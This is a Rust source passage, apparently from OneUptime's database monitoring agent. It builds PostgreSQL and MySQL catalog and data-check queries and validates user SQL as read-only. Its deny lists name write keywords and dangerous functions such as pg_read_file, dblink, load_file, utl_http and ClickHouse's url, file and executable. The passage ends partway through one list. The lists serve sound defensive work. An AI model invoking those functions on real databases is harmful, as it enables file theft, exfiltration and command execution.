//! The query shapes Data Observability reads a PostgreSQL or MySQL database with: every
//! statement there is, and nothing else (Node's `Common/Utils/DataObservability/DatabaseAgent/
//! DatabaseAgentStatements.ts` at `9d77202ce4e`).
//!
//! - the catalog: tables and views with their row estimates, sizes and read and write
//!   counters, their columns, how long the counters have counted, which views select from
//!   which tables, and how busy the server is - fixed statements, whose only value is a limit;
//! - a check: one aggregate over one table of the catalog, built here from its type and the
//!   names it reads, each name quoted as the engine quotes a name and every value it compares
//!   with bound - or, where the agent's owner turned it on, the person's own Custom SQL,
//!   wrapped so that only its rows are counted or limited;
//! - a freshness column: the newest value of one column of one table.
//!
//! OneUptime's workers read the catalog with these same statements, and their checks come out
//! of the server's builder as exactly the statements built here.

use crate::check_types::{
    is_column_check_type, is_query_check_type, is_sampleable_check_type, AVERAGE, CUSTOM_SQL,
    DISTINCT_COUNT, DUPLICATE_PERCENT, FAILING_ROWS, FORMAT_MISMATCH_PERCENT, INVALID_PERCENT,
    MAXIMUM, MAX_ACCEPTED_VALUES, MAX_SEGMENTS_PER_CHECK, MINIMUM, NULL_PERCENT, ORPHAN_COUNT,
    ROW_COUNT, SUM,
};
use crate::js::{js_trim, utf16_len, utf16_prefix};
use crate::work::{
    DatabaseAgentCheck, DatabaseAgentEngine, DatabaseAgentFreshnessRead,
    DATABASE_AGENT_MAX_CUSTOM_SQL_LENGTH, DATABASE_AGENT_MAX_IDENTIFIER_LENGTH,
    DATABASE_AGENT_MAX_PATTERN_LENGTH, DATABASE_AGENT_MAX_VALUE_LENGTH,
};
use std::collections::{HashMap, HashSet};

/// The alias a check's value is read under.
pub const DATABASE_AGENT_VALUE_ALIAS: &str = "value";

/// Why a check was not run, in a sentence (`DatabaseAgentRefusal`).
#[derive(Debug, Clone, PartialEq, Eq, thiserror::Error)]
#[error("{0}")]
pub struct DatabaseAgentRefusal(pub String);

fn refuse<T>(message: impl Into<String>) -> Result<T, DatabaseAgentRefusal> {
    Err(DatabaseAgentRefusal(message.into()))
}

/// Why a Custom SQL check does not run on an agent whose owner did not turn it on.
pub const CUSTOM_SQL_OFF_REFUSAL: &str = "This Database Agent runs no Custom SQL: its owner has not turned it on (ONEUPTIME_DATA_OBSERVABILITY_ALLOW_CUSTOM_SQL=true in its environment). The check's other types run as usual.";

// ---------------------------------------------------------------------------
// The catalog
// ---------------------------------------------------------------------------

/// The relations a PostgreSQL catalog read lists: tables, views, partitioned and foreign tables.
pub const POSTGRES_RELATION_FILTER: &str = r"c.relkind IN ('r', 'v', 'm', 'p', 'f')
      AND NOT c.relispartition
      AND n.nspname NOT IN ('pg_catalog', 'information_schema')
      AND n.nspname NOT LIKE 'pg\_toast%'
      AND n.nspname NOT LIKE 'pg\_temp\_%'";

/// Row estimate for one PostgreSQL relation (`rel` = `pg_class`, `stat` = `pg_stat_user_tables`):
/// uses `pg_class.reltuples` on read replicas (`pg_is_in_recovery()`), when no `pg_stat_user_tables`
/// row exists (materialized views), and after a failover/crash/stats reset when `n_live_tup` is 0
/// while `reltuples > 0` and the relation has not been vacuumed or analyzed since stats started.
fn postgres_row_estimate_sql(rel: &str, stat: &str) -> String {
    format!(
        "GREATEST(
          CASE
            WHEN pg_catalog.pg_is_in_recovery()
              OR {stat}.relid IS NULL
              OR (
                COALESCE({stat}.n_live_tup, 0) = 0
                AND {rel}.reltuples > 0
                AND {stat}.last_vacuum IS NULL
                AND {stat}.last_autovacuum IS NULL
                AND {stat}.last_analyze IS NULL
                AND {stat}.last_autoanalyze IS NULL
              )
              THEN {rel}.reltuples
            ELSE {stat}.n_live_tup
          END,
          0
        )"
    )
}

/// Every relation with its row estimate, size and read and write counters, at most `$1` of
/// them. Sizing every relation is the costly part, so a read that fails with sizes is tried
/// once more without them.
pub fn postgres_tables_sql(with_sizes: bool) -> String {
    let size = if with_sizes {
        "CASE
          WHEN c.relkind = 'p' THEN (
            SELECT SUM(pg_catalog.pg_total_relation_size(i.inhrelid))
            FROM pg_catalog.pg_inherits i WHERE i.inhparent = c.oid)
          WHEN c.relkind IN ('r', 'm') THEN pg_catalog.pg_total_relation_size(c.oid)
          ELSE NULL
        END::bigint"
    } else {
        "NULL::bigint"
    };
    let child_rows = postgres_row_estimate_sql("child", "cs");
    let rel_rows = postgres_row_estimate_sql("c", "s");
    format!(
        "SELECT n.nspname AS table_schema, c.relname AS table_name, c.relkind AS relkind,
        CASE
          WHEN c.relkind = 'p' THEN (
            SELECT SUM({child_rows})
            FROM pg_catalog.pg_inherits i
            JOIN pg_catalog.pg_class child ON child.oid = i.inhrelid
            LEFT JOIN pg_catalog.pg_stat_user_tables cs ON cs.relid = child.oid
            WHERE i.inhparent = c.oid)
          WHEN c.relkind IN ('r', 'm') THEN {rel_rows}
          ELSE NULL
        END::bigint AS estimated_rows,
        {size} AS size_bytes,
        CASE
          WHEN c.relkind = 'p' THEN (
            SELECT SUM(COALESCE(cs.n_tup_ins, 0) + COALESCE(cs.n_tup_upd, 0) + COALESCE(cs.n_tup_del, 0))
            FROM pg_catalog.pg_inherits i
            JOIN pg_catalog.pg_stat_user_tables cs ON cs.relid = i.inhrelid
            WHERE i.inhparent = c.oid)
          WHEN c.relkind IN ('r', 'm') AND s.relid IS NOT NULL
            THEN COALESCE(s.n_tup_ins, 0) + COALESCE(s.n_tup_upd, 0) + COALESCE(s.n_tup_del, 0)
          ELSE NULL
        END::bigint AS write_count,
        CASE
          WHEN c.relkind = 'p' THEN (
            SELECT SUM(COALESCE(cs.seq_scan, 0) + COALESCE(cs.idx_scan, 0))
            FROM pg_catalog.pg_inherits i
            JOIN pg_catalog.pg_stat_user_tables cs ON cs.relid = i.inhrelid
            WHERE i.inhparent = c.oid)
          WHEN c.relkind IN ('r', 'm') AND s.relid IS NOT NULL
            THEN COALESCE(s.seq_scan, 0) + COALESCE(s.idx_scan, 0)
          ELSE NULL
        END::bigint AS read_count
      FROM pg_catalog.pg_class c
      JOIN pg_catalog.pg_namespace n ON n.oid = c.relnamespace
      LEFT JOIN pg_catalog.pg_stat_user_tables s ON s.relid = c.oid
      WHERE {POSTGRES_RELATION_FILTER}
      ORDER BY n.nspname, c.relname
      LIMIT $1"
    )
}

/// Whether the server is a read replica.
pub const POSTGRES_RECOVERY_SQL: &str = "SELECT pg_catalog.pg_is_in_recovery() AS in_recovery";

/// How long the counters have counted: since the database's statistics were reset or, before
/// PostgreSQL 15, the server started - the later of the two.
pub const POSTGRES_STATS_RESET_SQL: &str = "SELECT EXTRACT(EPOCH FROM (now() - GREATEST(COALESCE(d.stats_reset, pg_catalog.pg_postmaster_start_time()), pg_catalog.pg_postmaster_start_time())))::bigint AS seconds
          FROM pg_catalog.pg_stat_database d WHERE d.datname = pg_catalog.current_database()";

/// Every column of every relation listed, at most `$1` of them.
pub fn postgres_columns_sql() -> String {
    format!(
        "SELECT n.nspname AS table_schema, c.relname AS table_name, a.attname AS column_name,
          pg_catalog.format_type(a.atttypid, a.atttypmod) AS data_type,
          NOT a.attnotnull AS is_nullable, a.attnum AS ordinal_position
        FROM pg_catalog.pg_attribute a
        JOIN pg_catalog.pg_class c ON c.oid = a.attrelid
        JOIN pg_catalog.pg_namespace n ON n.oid = c.relnamespace
        WHERE a.attnum > 0 AND NOT a.attisdropped
          AND {POSTGRES_RELATION_FILTER}
        ORDER BY n.nspname, c.relname, a.attnum
        LIMIT $1"
    )
}

/// A view's tables, PostgreSQL's and Redshift's alike: its rewrite rule depends on each table
/// and view it selects from (`pg_depend`). At most `$1`.
pub fn postgres_view_lineage_sql(schema_filter: &str) -> String {
    format!(
        r"SELECT DISTINCT sn.nspname AS upstream_schema, sc.relname AS upstream_table,
      vn.nspname AS downstream_schema, vc.relname AS downstream_table
    FROM pg_catalog.pg_depend d
    JOIN pg_catalog.pg_rewrite r ON r.oid = d.objid
    JOIN pg_catalog.pg_class vc ON vc.oid = r.ev_class
    JOIN pg_catalog.pg_namespace vn ON vn.oid = vc.relnamespace
    JOIN pg_catalog.pg_class sc ON sc.oid = d.refobjid
    JOIN pg_catalog.pg_namespace sn ON sn.oid = sc.relnamespace
    WHERE vc.relkind IN ('v', 'm')
      AND sc.relkind IN ('r', 'p', 'v', 'm', 'f')
      AND sc.oid <> vc.oid
      AND vn.nspname {schema_filter}
      AND vn.nspname NOT LIKE 'pg\_%'
    ORDER BY 3, 4, 1, 2
    LIMIT $1"
    )
}

/// Begins a transaction on Redshift for a statement that asks how long ago something was. The
/// times of Redshift's log are in UTC, and `GETDATE()` is in the time zone of the session.
pub const REDSHIFT_BEGIN_IN_UTC: &str = "BEGIN READ ONLY; SET LOCAL timezone TO 'UTC'";

/// PostgreSQL's view lineage, every schema but the system's.
pub fn postgres_view_lineage_sql_default() -> String {
    postgres_view_lineage_sql("NOT IN ('pg_catalog', 'information_schema')")
}

/// Half of its connections working at once is a server a check should leave alone.
pub const POSTGRES_BUSY_SQL: &str = "SELECT COUNT(*) FILTER (WHERE state = 'active' AND pid <> pg_catalog.pg_backend_pid()) AS active,
        pg_catalog.current_setting('max_connections')::int AS max_connections
       FROM pg_catalog.pg_stat_activity";

/// MySQL's system schemas.
pub const MYSQL_SCHEMA_FILTER: &str =
    "NOT IN ('mysql', 'information_schema', 'performance_schema', 'sys')";

/// Every table and view of the session's database (or every database), at most `?`.
pub fn mysql_tables_sql() -> String {
    format!(
        "SELECT TABLE_SCHEMA AS table_schema, TABLE_NAME AS table_name, TABLE_TYPE AS table_type,
          TABLE_ROWS AS estimated_rows,
          CASE WHEN TABLE_TYPE = 'BASE TABLE' THEN COALESCE(DATA_LENGTH, 0) + COALESCE(INDEX_LENGTH, 0) ELSE NULL END AS size_bytes,
          CASE WHEN UPDATE_TIME IS NULL THEN NULL ELSE TIMESTAMPDIFF(SECOND, UPDATE_TIME, NOW()) END AS seconds_since_change
        FROM information_schema.TABLES
        WHERE TABLE_SCHEMA {MYSQL_SCHEMA_FILTER}
          AND (DATABASE() IS NULL OR TABLE_SCHEMA = DATABASE())
        ORDER BY TABLE_SCHEMA, TABLE_NAME
        LIMIT ?"
    )
}

/// Each table's write and read counters, from `performance_schema`.
pub fn mysql_counters_sql() -> String {
    format!(
        "SELECT OBJECT_SCHEMA AS table_schema, OBJECT_NAME AS table_name,
            COUNT_INSERT + COUNT_UPDATE + COUNT_DELETE AS write_count,
            COUNT_READ AS read_count
          FROM performance_schema.table_io_waits_summary_by_table
          WHERE OBJECT_TYPE = 'TABLE'
            AND OBJECT_SCHEMA {MYSQL_SCHEMA_FILTER}
            AND (DATABASE() IS NULL OR OBJECT_SCHEMA = DATABASE())"
    )
}

/// `performance_schema` counts since the server started.
pub const MYSQL_UPTIME_SQL: &str = "SELECT VARIABLE_VALUE AS seconds FROM performance_schema.global_status WHERE VARIABLE_NAME = 'Uptime'";

/// Every column of every table listed, at most `?`.
pub fn mysql_columns_sql() -> String {
    format!(
        "SELECT TABLE_SCHEMA AS table_schema, TABLE_NAME AS table_name, COLUMN_NAME AS column_name,
          COLUMN_TYPE AS data_type, IS_NULLABLE AS is_nullable, ORDINAL_POSITION AS ordinal_position
        FROM information_schema.COLUMNS
        WHERE TABLE_SCHEMA {MYSQL_SCHEMA_FILTER}
          AND (DATABASE() IS NULL OR TABLE_SCHEMA = DATABASE())
        ORDER BY TABLE_SCHEMA, TABLE_NAME, ORDINAL_POSITION
        LIMIT ?"
    )
}

/// Each view's tables (MySQL 8.0.13 and later; MariaDB keeps none), at most `?`.
pub fn mysql_view_lineage_sql() -> String {
    format!(
        "SELECT VIEW_SCHEMA AS downstream_schema, VIEW_NAME AS downstream_table,
            TABLE_SCHEMA AS upstream_schema, TABLE_NAME AS upstream_table
          FROM information_schema.VIEW_TABLE_USAGE
          WHERE VIEW_SCHEMA {MYSQL_SCHEMA_FILTER}
            AND (DATABASE() IS NULL OR VIEW_SCHEMA = DATABASE())
          ORDER BY VIEW_SCHEMA, VIEW_NAME, TABLE_SCHEMA, TABLE_NAME
          LIMIT ?"
    )
}

/// How many of MySQL's threads run.
pub const MYSQL_THREADS_RUNNING_SQL: &str = "SHOW GLOBAL STATUS LIKE 'Threads_running'";
/// How many connections MySQL allows.
pub const MYSQL_MAX_CONNECTIONS_SQL: &str = "SELECT @@max_connections AS max_connections";

// ---------------------------------------------------------------------------
// A check
// ---------------------------------------------------------------------------

/// The one statement a check runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DatabaseAgentStatement {
    /// The SQL.
    pub sql: String,
    /// Its parameters, in order, for the engine's placeholders: `$1` (PostgreSQL), `?` (MySQL).
    pub params: Vec<String>,
    /// Whether it reads one row per segment.
    pub is_segmented: bool,
}

/// `quoteDatabaseAgentIdentifier`: a name as the engine quotes one - a name is data, never SQL.
pub fn quote_identifier(
    engine: DatabaseAgentEngine,
    name: &str,
) -> Result<String, DatabaseAgentRefusal> {
    if name.is_empty()
        || utf16_len(name) > DATABASE_AGENT_MAX_IDENTIFIER_LENGTH
        || name.contains('\0')
    {
        return refuse(format!(
            "\"{}\" is not a name a check can read.",
            utf16_prefix(name, 50)
        ));
    }
    Ok(match engine {
        DatabaseAgentEngine::Mysql => format!("`{}`", name.replace('`', "``")),
        DatabaseAgentEngine::Postgresql => format!("\"{}\"", name.replace('"', "\"\"")),
    })
}

/// `getDatabaseAgentTableReference`: MySQL's schema is its database; the session's database is
/// the store's.
pub fn table_reference(
    engine: DatabaseAgentEngine,
    schema_name: &str,
    table_name: &str,
) -> Result<String, DatabaseAgentRefusal> {
    if schema_name.is_empty() {
        quote_identifier(engine, table_name)
    } else {
        Ok(format!(
            "{}.{}",
            quote_identifier(engine, schema_name)?,
            quote_identifier(engine, table_name)?
        ))
    }
}

fn placeholder(engine: DatabaseAgentEngine, index: usize) -> String {
    match engine {
        DatabaseAgentEngine::Mysql => "?".to_string(),
        DatabaseAgentEngine::Postgresql => format!("${index}"),
    }
}

fn as_text(engine: DatabaseAgentEngine, expression: &str) -> String {
    match engine {
        DatabaseAgentEngine::Mysql => format!("CAST({expression} AS CHAR)"),
        DatabaseAgentEngine::Postgresql => format!("CAST({expression} AS TEXT)"),
    }
}

fn as_number(engine: DatabaseAgentEngine, expression: &str) -> String {
    match engine {
        DatabaseAgentEngine::Mysql => format!("({expression}) + 0"),
        DatabaseAgentEngine::Postgresql => format!("CAST({expression} AS DOUBLE PRECISION)"),
    }
}

fn require_column(check: &DatabaseAgentCheck) -> Result<&str, DatabaseAgentRefusal> {
    match check.column_name.as_deref() {
        Some(column) if !column.is_empty() => Ok(column),
        _ => refuse(format!("A {} check needs a column.", check.check_type)),
    }
}

/// The rows an Invalid Percent or a Format Mismatch Percent check counts.
fn violation(
    engine: DatabaseAgentEngine,
    check: &DatabaseAgentCheck,
    params: &mut Vec<String>,
) -> Result<String, DatabaseAgentRefusal> {
    let column = quote_identifier(engine, require_column(check)?)?;
    if check.check_type == INVALID_PERCENT {
        let values: Vec<&String> = check
            .accepted_values
            .iter()
            .flatten()
            .take(MAX_ACCEPTED_VALUES)
            .collect();
        if values.is_empty() {
            return refuse("An Invalid Percent check needs at least one accepted value.");
        }
        let placeholders: Vec<String> = values
            .into_iter()
            .map(|value| {
                params.push(utf16_prefix(value, DATABASE_AGENT_MAX_VALUE_LENGTH).to_string());
                placeholder(engine, params.len())
            })
            .collect();
        return Ok(format!(
            "{column} IS NOT NULL AND {} NOT IN ({})",
            as_text(engine, &column),
            placeholders.join(", ")
        ));
    }
    let pattern = utf16_prefix(
        check.pattern.as_deref().unwrap_or_default(),
        DATABASE_AGENT_MAX_PATTERN_LENGTH,
    );
    if pattern.is_empty() {
        return refuse("A Format Mismatch Percent check needs a pattern.");
    }
    params.push(pattern.to_string());
    let mismatch = match engine {
        DatabaseAgentEngine::Mysql => format!(
            "{} NOT REGEXP {}",
            as_text(engine, &column),
            placeholder(engine, params.len())
        ),
        DatabaseAgentEngine::Postgresql => format!(
            "{} !~ {}",
            as_text(engine, &column),
            placeholder(engine, params.len())
        ),
    };
    Ok(format!("{column} IS NOT NULL AND {mismatch}"))
}

/// A number as JavaScript writes it in a template string (`${percent / 100}`).
pub fn js_number_text(value: f64) -> String {
    if value.is_finite() && value.fract() == 0.0 && value.abs() < 1e21 {
        format!("{}", value as i64)
    } else if value.is_finite() {
        // The shortest text that reads back as the number, as JavaScript writes it between
        // 1e-6 and 1e21: a share of the rows a check samples is always within.
        format!("{value}")
    } else if value.is_nan() {
        "NaN".to_string()
    } else if value > 0.0 {
        "Infinity".to_string()
    } else {
        "-Infinity".to_string()
    }
}

struct Sample {
    from: String,
    where_clause: Option<String>,
}

/// Reading a share of a table's rows, the engine's own way: PostgreSQL skips whole pages;
/// MySQL has only a filter on a random number.
fn sample_of(engine: DatabaseAgentEngine, table: &str, percent: Option<f64>) -> Sample {
    match percent {
        Some(percent) if percent > 0.0 && percent < 100.0 => match engine {
            DatabaseAgentEngine::Mysql => Sample {
                from: table.to_string(),
                where_clause: Some(format!("RAND() < {}", js_number_text(percent / 100.0))),
            },
            DatabaseAgentEngine::Postgresql => Sample {
                from: format!("{table} TABLESAMPLE SYSTEM ({})", js_number_text(percent)),
                where_clause: None,
            },
        },
        _ => Sample {
            from: table.to_string(),
            where_clause: None,
        },
    }
}

/// A value of the check's own: one aggregate over the table's rows.
fn value_expression(
    engine: DatabaseAgentEngine,
    check: &DatabaseAgentCheck,
    params: &mut Vec<String>,
) -> Result<String, DatabaseAgentRefusal> {
    if check.check_type == ROW_COUNT {
        return Ok("COUNT(*)".to_string());
    }
    let column = quote_identifier(engine, require_column(check)?)?;
    Ok(match check.check_type.as_str() {
        NULL_PERCENT => format!(
            "100.0 * SUM(CASE WHEN {column} IS NULL THEN 1 ELSE 0 END) / NULLIF(COUNT(*), 0)"
        ),
        DUPLICATE_PERCENT => format!(
            "100.0 * (COUNT({column}) - COUNT(DISTINCT {column})) / NULLIF(COUNT({column}), 0)"
        ),
        DISTINCT_COUNT => format!("COUNT(DISTINCT {column})"),
        MINIMUM => as_number(engine, &format!("MIN({column})")),
        MAXIMUM => as_number(engine, &format!("MAX({column})")),
        AVERAGE => format!("AVG({})", as_number(engine, &column)),
        SUM => format!("COALESCE(SUM({}), 0)", as_number(engine, &column)),
        INVALID_PERCENT | FORMAT_MISMATCH_PERCENT => format!(
            "100.0 * SUM(CASE WHEN {} THEN 1 ELSE 0 END) / NULLIF(COUNT({column}), 0)",
            violation(engine, check, params)?
        ),
        other => return refuse(format!("{other} is not a check on one column.")),
    })
}

/// The rows of an Orphan Count check: a value with no row to refer to.
fn orphans_of(
    engine: DatabaseAgentEngine,
    check: &DatabaseAgentCheck,
    table: &str,
) -> Result<(String, String), DatabaseAgentRefusal> {
    let column = quote_identifier(engine, require_column(check)?)?;
    let (Some(reference_table), Some(reference_column)) = (
        check
            .reference_table_name
            .as_deref()
            .filter(|t| !t.is_empty()),
        check
            .reference_column_name
            .as_deref()
            .filter(|c| !c.is_empty()),
    ) else {
        return refuse("An Orphan Count check needs the table and column it refers to.");
    };
    let reference = table_reference(
        engine,
        check.reference_schema_name.as_deref().unwrap_or_default(),
        reference_table,
    )?;
    let reference_column = quote_identifier(engine, reference_column)?;
    Ok((
        format!("{table} AS checked LEFT JOIN {reference} AS referenced ON checked.{column} = referenced.{reference_column}"),
        format!("checked.{column} IS NOT NULL AND referenced.{reference_column} IS NULL"),
    ))
}

fn with_segments(
    engine: DatabaseAgentEngine,
    value: &str,
    from: &str,
    where_clause: Option<&str>,
    segment: &str,
) -> String {
    let where_text = where_clause
        .map(|w| format!(" WHERE {w}"))
        .unwrap_or_default();
    format!(
        "SELECT {} AS segment, {value} AS value FROM {from}{where_text} GROUP BY {segment} ORDER BY COUNT(*) DESC LIMIT {MAX_SEGMENTS_PER_CHECK}",
        as_text(engine, segment)
    )
}

/// SQL dialect nuances for read-only statement validation: comments, dollar-quoted strings,
/// bracketed identifiers, and where a word or a statement begins.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SqlReadOnlyDialect {
    /// PostgreSQL and compatible engines (Redshift, CockroachDB): `--`, which a carriage return
    /// ends as well, `/* */`, `'...'`/`"..."`, and `$tag$...$tag$` dollar-quoted strings.
    Postgres,
    /// MySQL / MariaDB: `--` only starts a line comment when followed by an ASCII blank or control
    /// character, or EOF; `#` starts a line comment; `/* */`; `'...'`/`"..."`/`\`...\``.
    MySql,
    /// ClickHouse: `--` and `#` line comments, `/* */`, `'...'`/`"..."`/`\`...\``.
    ClickHouse,
    /// SQL Server / Dataverse T-SQL: `--`, which a carriage return ends as well, `/* */`,
    /// `'...'`/`"..."`, and `[...]` bracketed identifiers (with `]]` escape). A word may follow a
    /// number without a blank, and a query is one `SELECT` alone ([`beyond_one_select`]).
    MsSql,
    /// Oracle: `--`, `/* */`, `'...'`/`"..."`.
    Oracle,
    /// Dialect-agnostic conservative mode when the target engine is not known: refuses
    /// dialect-ambiguous constructs (`--` followed by non-whitespace, `#` outside quotes,
    /// `//` outside quotes, `$tag$` dollar-quote delimiters, and `[...]` containing quotes or
    /// comment openers) so no parser differential can smuggle a second statement or write keyword.
    Generic,
}

impl SqlReadOnlyDialect {
    /// Maps a database engine identifier (Data Observability or live data source) to its
    /// read-only SQL validation dialect.
    pub fn from_engine(engine: &str) -> Self {
        match engine.trim().to_ascii_lowercase().as_str() {
            "postgresql" | "postgres" | "redshift" | "cockroachdb" => Self::Postgres,
            "mysql" | "mariadb" => Self::MySql,
            "clickhouse" => Self::ClickHouse,
            "sqlserver" | "mssql" | "dataverse" => Self::MsSql,
            "oracle" => Self::Oracle,
            _ => Self::Generic,
        }
    }
}

impl From<DatabaseAgentEngine> for SqlReadOnlyDialect {
    fn from(engine: DatabaseAgentEngine) -> Self {
        match engine {
            DatabaseAgentEngine::Postgresql => Self::Postgres,
            DatabaseAgentEngine::Mysql => Self::MySql,
        }
    }
}

/// The words a read never needs: each changes data, runs DDL/session/admin side effects, or
/// runs something that could (and any word that starts `xp_` or `sp_`).
const WRITE_WORDS: [&str; 42] = [
    "insert",
    "update",
    "delete",
    "merge",
    "drop",
    "alter",
    "create",
    "truncate",
    "grant",
    "revoke",
    "exec",
    "execute",
    "call",
    "copy",
    "into",
    "commit",
    "rollback",
    "begin",
    "set",
    "do",
    "savepoint",
    "prepare",
    "deallocate",
    "outfile",
    "dumpfile",
    "openrowset",
    "openquery",
    "opendatasource",
    "openxml",
    "load",
    "start",
    "lock",
    "handler",
    "replace",
    "vacuum",
    "analyze",
    "reindex",
    "listen",
    "notify",
    "reset",
    "discard",
    "explain",
];

fn is_word_byte(byte: u8) -> bool {
    byte.is_ascii_alphanumeric() || byte == b'_'
}

/// The ASCII words of `text`, as `\b...\b` in a JavaScript regular expression without the
/// `u` flag sees them: maximal runs of `[A-Za-z0-9_]`, with where each starts.
pub fn ascii_words(text: &str) -> Vec<(usize, &str)> {
    let bytes = text.as_bytes();
    let mut words = Vec::new();
    let mut start: Option<usize> = None;
    for (index, byte) in bytes.iter().enumerate() {
        match (is_word_byte(*byte), start) {
            (true, None) => start = Some(index),
            (false, Some(at)) => {
                words.push((at, &text[at..index]));
                start = None;
            }
            _ => {}
        }
    }
    if let Some(at) = start {
        words.push((at, &text[at..]));
    }
    words
}

/// `WRITE_WORDS.test(text)`: whether `text` holds a word that changes data or runs something.
pub fn holds_write_word(text: &str) -> bool {
    ascii_words(text).into_iter().any(|(_, word)| {
        let lower = word.to_ascii_lowercase();
        WRITE_WORDS.contains(&lower.as_str())
            || ((lower.starts_with("xp_") || lower.starts_with("sp_")) && lower.len() > 3)
    })
}

/// `READ_START.test(text)`: whether `text` starts with SELECT or WITH.
pub fn starts_as_read(text: &str) -> bool {
    let trimmed_start = text.trim_start_matches(crate::js::is_js_white_space);
    let offset = text.len() - trimmed_start.len();
    ascii_words(text).first().is_some_and(|(at, word)| {
        *at == offset && matches!(word.to_ascii_lowercase().as_str(), "select" | "with")
    })
}

/// `text.trim().replace(/;\s*$/, "")`: the trimmed text without its last semicolon.
pub fn without_trailing_semicolon(text: &str) -> &str {
    let trimmed = js_trim(text);
    trimmed.strip_suffix(';').unwrap_or(trimmed)
}

const WRITE_REFUSAL: &str =
    "The query may only read: it holds a word that changes data or runs something.";
const UNBALANCED_PARENS_REFUSAL: &str = "The query has unbalanced parentheses.";

// What databases do not all read alike is refused, and says so.
const ZERO_CHARACTER_REFUSAL: &str =
    "Take the zero character (NUL) out of the query: databases read it in two ways.";
const BACKSLASH_REFUSAL: &str = "Write a quote inside a text twice (''), not with a backslash \
     before it: databases read a backslash in two ways.";
const RUN_COMMENT_REFUSAL: &str = "Take out the comment that begins with /*! or /*M!: some \
     databases run what is in it.";
const LIMIT_HINT_REFUSAL: &str = "Take out the optimizer hint that changes a setting or a limit \
     (SET_VAR, MAX_EXECUTION_TIME, RESOURCE_GROUP, MEMORY_QUOTA), or that holds a quote.";
const NESTED_COMMENT_REFUSAL: &str =
    "Take out the comment inside a comment: databases read it in two ways.";
const COMMENT_START_REFUSAL: &str = "Begin a comment with -- and a blank: without the blank, or \
     with # or //, databases read it in two ways.";
const NUMBER_SIGN_REFUSAL: &str = "Begin a comment after a currency sign ($) or an unfinished \
     number (5e) on a new line: databases read -- there in two ways.";
const LINE_END_REFUSAL: &str = "End each line with a line feed (LF or CR LF): databases read a \
     carriage return (CR) alone in two ways.";
const DOLLAR_QUOTE_REFUSAL: &str =
    "Write a text between single quotes ('), not between dollar signs ($$).";
const ORACLE_ALT_QUOTE_REFUSAL: &str =
    "Write a text between single quotes ('), not with Oracle alternative quotes (q'...').";
const TRIPLE_QUOTE_REFUSAL: &str =
    "Write a text between single quotes ('), not triple quotes (''' or \"\"\").";
const CLICKHOUSE_EXTERNAL_REFUSAL: &str =
    "The query calls an external or filesystem table function, or sets a setting that may lift a limit, which is not allowed in read-only ClickHouse queries.";
const FORBIDDEN_FUNCTION_REFUSAL: &str =
    "The query calls a server-side, filesystem, or network function that is not allowed in read-only queries.";
const UNICODE_IDENT_REFUSAL: &str =
    "PostgreSQL Unicode-escaped identifiers (U&\"...\") are not allowed in read-only queries.";

/// Server-side, filesystem, and network functions/packages that are unsafe even inside read-only
/// transactions across PostgreSQL, MySQL, SQL Server, Oracle, Databricks, and Snowflake.
pub const FORBIDDEN_SQL_FUNCTIONS_ALWAYS: &[&str] = &[
    // PostgreSQL host/file/admin/remote helpers
    "pg_read_file",
    "pg_read_binary_file",
    "pg_ls_dir",
    "pg_stat_file",
    "pg_file_write",
    "pg_file_unlink",
    "pg_file_rename",
    "pg_terminate_backend",
    "pg_cancel_backend",
    "pg_reload_conf",
    "pg_rotate_logfile",
    "pg_promote",
    "pg_switch_wal",
    "pg_create_restore_point",
    "pg_backup_start",
    "pg_backup_stop",
    "pg_create_physical_replication_slot",
    "pg_create_logical_replication_slot",
    "pg_drop_replication_slot",
    "pg_copy_physical_replication_slot",
    "pg_copy_logical_replication_slot",
    "pg_logical_slot_get_changes",
    "pg_logical_slot_get_binary_changes",
    "pg_replication_slot_advance",
    "pg_advisory_lock",
    "pg_advisory_lock_shared",
    "pg_try_advisory_lock",
    "pg_try_advisory_lock_shared",
    "pg_advisory_unlock",
    "pg_advisory_unlock_shared",
    "pg_advisory_unlock_all",
    "pg_log_backend_memory_contexts",
    "pg_stat_reset",
    "pg_stat_reset_shared",
    "pg_stat_reset_single_table_counters",
    "pg_stat_reset_single_function_counters",
    "pg_stat_reset_slru",
    "pg_stat_reset_replication_slot",
    "pg_stat_reset_subscription_stats",
    "pg_notify",
    "set_config",
    "query_to_xml",
    "query_to_xmlschema",
    "query_to_xml_and_xmlschema",
    "cursor_to_xml",
    "cursor_to_xmlschema",
    "lo_import",
    "lo_export",
    "lo_get",
    "lo_put",
    "lo_from_bytea",
    "lo_unlink",
    "dblink",
    "dblink_exec",
    "dblink_connect",
    "dblink_connect_u",
    "dblink_send_query",
    // MySQL
    "load_file",
    // SQL Server filesystem & UNC/SMB coercion TVFs
    "fn_get_audit_file",
    "fn_get_audit_file_v2",
    "dm_os_file_exists",
    "dm_os_enumerate_filesystem",
    "fn_xe_file_target_read_file",
    "fn_trace_gettable",
    "fn_dump_dblog",
    // Oracle outbound network, filesystem, and dynamic-SQL packages/types
    "utl_http",
    "httpuritype",
    "urifactory",
    "apex_web_service",
    "utl_inaddr",
    "utl_tcp",
    "utl_smtp",
    "utl_file",
    "dbms_ldap",
    "dbms_xmlgen",
    "dbms_xmlquery",
    "dbms_sql",
    "drithsx",
    "xmltype",
    // BigQuery & Databricks external-query / host-file functions
    "external_query",
    "http_request",
    "read_files",
];

/// Oracle package and type identifiers forbidden when referenced via member access
/// (`PACKAGE.METHOD(...)`), shared with quoted-identifier checks in `ou-domain-platform`.
pub const FORBIDDEN_ORACLE_MEMBER_PACKAGES: &[&str] = &[
    "utl_http",
    "httpuritype",
    "urifactory",
    "apex_web_service",
    "utl_inaddr",
    "utl_tcp",
    "utl_smtp",
    "utl_file",
    "dbms_ldap",
    "dbms_xmlgen",
    "dbms_xmlquery",
    "dbms_sql",
    "drithsx",
    "xmltype",
];

/// ClickHouse `SELECT`-callable external, filesystem, cluster, script, and lakehouse table
/// functions blocked in read-only queries.
pub const CLICKHOUSE_FORBIDDEN_CALLS: &[&str] = &[
    "url",
    "urlcluster",
    "remote",
    "remotesecure",
    "s3",
    "s3cluster",
    "s3queue",
    "gcs",
    "gcscluster",
    "hdfs",
    "hdfscluster",
    "azureblobstorage",
    "azureblobstoragecluster",
    "azurequeue",
    "cosn",
    "cosncluster",
    "oss",
    "osscluster",
    "file",
    "filecluster",
    "sqlite",
    "mysql",
    "postgresql",
    "mongodb",
    "redis",
    "jdbc",
    "odbc",
    "input",
    "executable",
    "executablepool",
    "iceberg",
    "icebergcluster",
    "icebergs3",
    "icebergs3cluster",
    "icebergazure",
